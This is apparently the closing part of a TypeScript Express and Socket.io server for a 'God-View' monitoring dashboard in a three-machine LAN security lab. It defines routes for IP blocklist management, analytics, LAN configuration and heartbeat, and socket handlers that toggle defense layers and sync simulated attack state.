  const autoState = defense.getAutoMitigationState();
  res.status(200).json({
    success: true,
    count: autoState.active_blocklist.length,
    blocklist: autoState.active_blocklist,
    whitelist_ips: autoState.whitelist_ips,
    auto_mitigation: autoState,
  });
});

/**
 * POST /api/defense/blocklist/block — Quản trị viên bấm Chặn IP thủ công (MANUAL_ADMIN)
 */
app.post('/api/defense/blocklist/block', async (req: Request, res: Response) => {
  const { ip, reason, enforcement, duration_ms } = req.body || {};
  if (!ip || typeof ip !== 'string') {
    res.status(400).json({ success: false, message: 'Vui lòng nhập địa chỉ IP cần chặn.' });
    return;
  }
  const validEnforcement: IpBlockEnforcementLayer =
    enforcement === 'L1_IPTABLES' || enforcement === 'L3_APP_BAN' || enforcement === 'BOTH'
      ? enforcement
      : 'BOTH';
  try {
    const result = await defense.blockIp({
      ip,
      reason: typeof reason === 'string' && reason.trim() ? reason.trim() : 'Manual IP block by Admin on God-View Monitor',
      source: 'MANUAL_ADMIN',
      enforcement: validEnforcement,
      rule_id: null,
      duration_ms: typeof duration_ms === 'number' ? duration_ms : null,
    });
    broadcastAutoMitigation();
    res.status(200).json({
      success: true,
      message: `Đã chặn thủ công IP ${result.entry.ip} (${validEnforcement}).`,
      ...result,
      auto_mitigation: defense.getAutoMitigationState(),
    });
  } catch (error) {
    res.status(400).json({
      success: false,
      message: error instanceof Error ? error.message : 'Không thể chặn IP này.',
    });
  }
});

/**
 * POST /api/defense/blocklist/unblock — Quản trị viên bấm Gỡ chặn IP thủ công
 */
app.post('/api/defense/blocklist/unblock', async (req: Request, res: Response) => {
  const { ip } = req.body || {};
  if (!ip || typeof ip !== 'string') {
    res.status(400).json({ success: false, message: 'Vui lòng cung cấp IP cần gỡ chặn.' });
    return;
  }
  const result = await defense.unblockIp(ip);
  broadcastAutoMitigation();
  res.status(200).json({
    success: true,
    message: result.removed ? `Đã gỡ chặn IP ${result.ip}.` : `IP ${result.ip} không có trong danh sách chặn.`,
    ...result,
    auto_mitigation: defense.getAutoMitigationState(),
  });
});

/**
 * DELETE /api/defense/blocklist — Xóa toàn bộ Active IP Blocklist
 */
app.delete('/api/defense/blocklist', async (_req: Request, res: Response) => {
  const result = await defense.clearBlocklist();
  broadcastAutoMitigation();
  res.status(200).json({
    success: true,
    message: `Đã xóa ${result.cleared_count} IP khỏi Active IP Blocklist.`,
    ...result,
    auto_mitigation: defense.getAutoMitigationState(),
  });
});

// Đồng bộ động toàn bộ trạng thái khi cấu hình IP LAN 3 máy thay đổi lúc runtime (F1-T1)
function syncLanConfigToRuntimeState() {
  const cfg = lanConfigManager.getConfig();
  const targetChanged = defense.setTargetUrl(cfg.endpoints.target_app_url);
  defense.setTargetAgentUrl(cfg.endpoints.target_agent_url);
  defense.setAttackerUrl(cfg.endpoints.attacker_url);
  defense.setWhitelistIps(cfg.endpoints.whitelist_ips);
  broadcastAutoMitigation();

  // Đồng bộ IP trong bảng ARP mẫu nếu chưa bị đầu độc & đồng bộ IP RST/Reverse Shell
  if (!networkState.mitm_active) {
    networkState.arp_table = networkState.arp_table.map((entry) => {
      if (entry.role === 'CLIENT') return { ...entry, ip: cfg.endpoints.client_ip };
      if (entry.role === 'TARGET_SERVER') return { ...entry, ip: cfg.endpoints.target_ip };
      if (entry.role === 'HACKER') return { ...entry, ip: cfg.endpoints.attacker_ip };
      return entry;
    });
  }
  networkState.rst_injection.victim_ip = cfg.endpoints.client_ip;
  networkState.rst_injection.target_ip = cfg.endpoints.target_ip;
  osL7State.reverse_shell.server_ip = cfg.endpoints.target_ip;
  osL7State.reverse_shell.hacker_ip = cfg.endpoints.attacker_ip;

  io.emit('LAN_CONFIG_UPDATE', {
    lan_config: cfg,
    nodes: config.nodes,
    detected_monitor_ips: lanConfigManager.getDetectedMonitorIps(),
  });
  io.emit('NETWORK_STATE_UPDATE', {
    network_state: networkState,
    metrics: socketMetrics,
  });

  if (targetChanged) {
    void defense.read().then(broadcastDefense).catch(broadcastDefense);
    void defense
      .syncBlocklistFromTarget()
      .then((changed) => {
        if (changed) broadcastAutoMitigation();
      })
      .catch(() => {});
  }
}

/**
 * GET /api/analytics/summary
 * Thống kê tổng hợp phục vụ Dashboard Analytics & Xuất Snapshot báo cáo
 */
app.get('/api/analytics/summary', (_req: Request, res: Response) => {
  const ruleStats = detectionEngine.getRuleStats();
  const packetStats = detectionEngine.getPacketStats();
  const autoState = defense.getAutoMitigationState();
  const totalAttackHits = ruleStats.total_hits;
  const blockRatePct =
    totalAttackHits > 0
      ? Math.round((ruleStats.mitigated_hits / totalAttackHits) * 1000) / 10
      : 0;

  res.status(200).json({
    success: true,
    generated_at: new Date().toISOString(),
    kpi: {
      total_attacks: totalAttackHits,
      mitigated_attacks: ruleStats.mitigated_hits,
      unmitigated_attacks: ruleStats.unmitigated_hits,
      block_rate_pct: blockRatePct,
      suppressed_alerts: ruleStats.suppressed_hits,
      by_layer: ruleStats.by_layer,
      mitigated_by_layer: ruleStats.mitigated_by_layer,
      unmitigated_by_layer: ruleStats.unmitigated_by_layer,
      active_blocked_ips: autoState.active_blocklist.length,
      auto_blocked_ips: autoState.metrics.auto_blocked_count,
      manual_blocked_ips: autoState.metrics.manual_blocked_count,
      last_auto_reaction_ms: autoState.metrics.last_reaction_ms,
      avg_auto_reaction_ms: autoState.metrics.avg_reaction_ms,
      total_auto_actions: autoState.metrics.total_auto_actions,
    },
    defense_layers: defense.getLayersState(),
    packet_stats: packetStats,
    rule_stats: ruleStats,
    auto_mitigation: autoState,
  });
});

lanConfigManager.onChange(() => {
  syncLanConfigToRuntimeState();
});

app.get('/api/config', (_req: Request, res: Response) => {
  res.json({
    nodes: config.nodes,
    metrics_source: socketMetrics.source,
    lan_config: lanConfigManager.getConfig(),
    detected_monitor_ips: lanConfigManager.getDetectedMonitorIps(),
  });
});

/**
 * F1-T1: GET /api/lan/config — Lấy cấu hình động 3 máy thật trên mạng LAN
 */
app.get('/api/lan/config', (_req: Request, res: Response) => {
  res.json({
    success: true,
    lan_config: lanConfigManager.getConfig(),
    nodes: config.nodes,
    detected_monitor_ips: lanConfigManager.getDetectedMonitorIps(),
  });
});

/**
 * F1-T1: PUT /api/lan/config — Cập nhật động IP/Endpoint Target & Attacker không cần restart server
 */
app.put('/api/lan/config', (req: Request, res: Response) => {
  const patch = (req.body || {}) as LanConfigPatch;
  try {
    const updated = lanConfigManager.update(patch);
    res.status(200).json({
      success: true,
      message: 'Đã cập nhật cấu hình mạng LAN 3 máy và đồng bộ tới God-View.',
      lan_config: updated,
      nodes: config.nodes,
      detected_monitor_ips: lanConfigManager.getDetectedMonitorIps(),
    });
  } catch (error) {
    res.status(400).json({
      success: false,
      message: error instanceof Error ? error.message : 'Cấu hình LAN không hợp lệ.',
    });
  }
});

/**
 * F1-T1: GET /api/lan/status — Trạng thái sức khỏe kết nối thực tế 3 máy LAN (LAN Heartbeat)
 */
app.get('/api/lan/status', (_req: Request, res: Response) => {
  res.status(200).json({
    success: true,
    heartbeat: lanHeartbeat.getSnapshot(),
  });
});

/**
 * F1-T1: POST /api/lan/probe — Chủ động kiểm tra kết nối (ping/HTTP probe) tới Máy 1 & Máy 2 ngay lập tức
 */
app.post('/api/lan/probe', async (_req: Request, res: Response) => {
  const snapshot = await lanHeartbeat.probeAll();
  res.status(200).json({
    success: true,
    heartbeat: snapshot,
  });
});

/**
 * GET /api/health
 */
app.get('/api/health', (req: Request, res: Response) => {
  res.status(200).json({
    status: 'ONLINE',
    service: 'God-View Ingestion & WebSocket Hub',
    port: config.port,
    deployment_mode: lanConfigManager.getConfig().deployment_mode,
    monitor_ip: config.nodes.monitor,
    buffer_items: telemetryBuffer.size(),
    capacity: telemetryBuffer.getCapacity(),
    connected_clients: io.engine.clientsCount,
    timestamp: new Date().toISOString(),
  });
});

// ==========================================
// SERVE STATIC FRONTEND (god-view/client/)
// ==========================================
app.use(express.static(config.clientDir));

// Fallback route cho Single Page Application
app.get('*', (req: Request, res: Response, next) => {
  if (req.path.startsWith('/api')) {
    return next();
  }
  res.sendFile(path.join(config.clientDir, 'index.html'));
});

// ==========================================
// SOCKET.IO EVENT HANDLERS
// ==========================================
io.on('connection', (socket) => {
  console.log(`[Socket.io] Client kết nối: ${socket.id}`);

  // Gửi trạng thái ban đầu và lịch sử log cho client mới kết nối
  socket.emit('INITIAL_STATE', {
    history: telemetryBuffer.getAll(),
    attack_events: [...attackEvents.values()],
    nodes: config.nodes,
    lan_config: lanConfigManager.getConfig(),
    lan_heartbeat: lanHeartbeat.getSnapshot(),
    detected_monitor_ips: lanConfigManager.getDetectedMonitorIps(),
    metrics: socketMetrics,
    network_state: networkState,
    os_l7_state: osL7State,
    kill_chain: killChainState,
    defense_l3_state: defense.state,
    defense_l1_network: defense.l1Network,
    defense_l2_os: defense.l2Os,
    defense_layers: defense.getLayersState(),
    detection_snapshot: detectionEngine.getSnapshot(),
    auto_mitigation: defense.getAutoMitigationState(),
    capacity: telemetryBuffer.getCapacity(),
  });

  // Đo RTT Latency: Client gửi ping_rtt kèm client_time, server phản hồi
  socket.on('ping_rtt', (data: { client_time: number }) => {
    socket.emit('pong_rtt', {
      client_time: data.client_time,
      server_time: Date.now(),
    });
  });

  // Client yêu cầu toggle khiên chắn trực tiếp từ socket (hỗ trợ cả 3 lớp L1, L2, L3)
  socket.on('TOGGLE_DEFENSE', async (data?: { layer?: string; flag?: string; enabled?: boolean }) => {
    const layer = data && isDefenseLayerId(data.layer) ? data.layer : 'l3';
    const enabled = data && typeof data.enabled === 'boolean' ? data.enabled : undefined;
    if (layer === 'l1' || layer === 'l2') {
      const { active } = await defense.setLayerAndSync(layer, enabled);
      applyLayerSideEffects(layer, active);
      broadcastDefense();
      return;
    }
    try {
      const flag = data && isDefenseSubFlag(data.flag) ? data.flag : undefined;
      await defense.change({ flag, enabled });
      broadcastDefense();
    } catch {
      broadcastDefense();
      socket.emit('DEFENSE_ERROR', { message: 'Không xác nhận được trạng thái từ Target.' });
    }
  });

  void defense.read().then(broadcastDefense).catch(broadcastDefense);
  void defense
    .syncBlocklistFromTarget()
    .then((changed) => {
      if (changed) broadcastAutoMitigation();
    })
    .catch(() => {});

  socket.on('disconnect', () => {
    console.log(`[Socket.io] Client ngắt kết nối: ${socket.id}`);
  });
});

server.on('close', () => {
  lanHeartbeat.stop();
});

// Khởi động HTTP & WebSocket server
server.listen(config.port, config.host, () => {
  const lanCfg = lanConfigManager.getConfig();
  lanHeartbeat.start();
  console.log('====================================================');
  console.log(`[God-View Hub] Máy 3 (Monitor) chạy tại: http://${config.host}:${config.port}`);
  console.log(`[God-View Hub] Dashboard LAN URL: http://${lanCfg.endpoints.monitor_ip}:${config.port}`);
  console.log(`[God-View Hub] Máy 1 (Target App): ${lanCfg.endpoints.target_app_url}`);
  console.log(`[God-View Hub] Máy 2 (Attacker):   ${lanCfg.endpoints.attacker_url}`);
  console.log(`[God-View Hub] Mode: ${lanCfg.deployment_mode} (${lanCfg.config_source}) | Buffer: ${config.maxBufferSize}`);
  console.log('====================================================');
});

export { app, server, io, lanConfigManager, lanHeartbeat, detectionEngine };
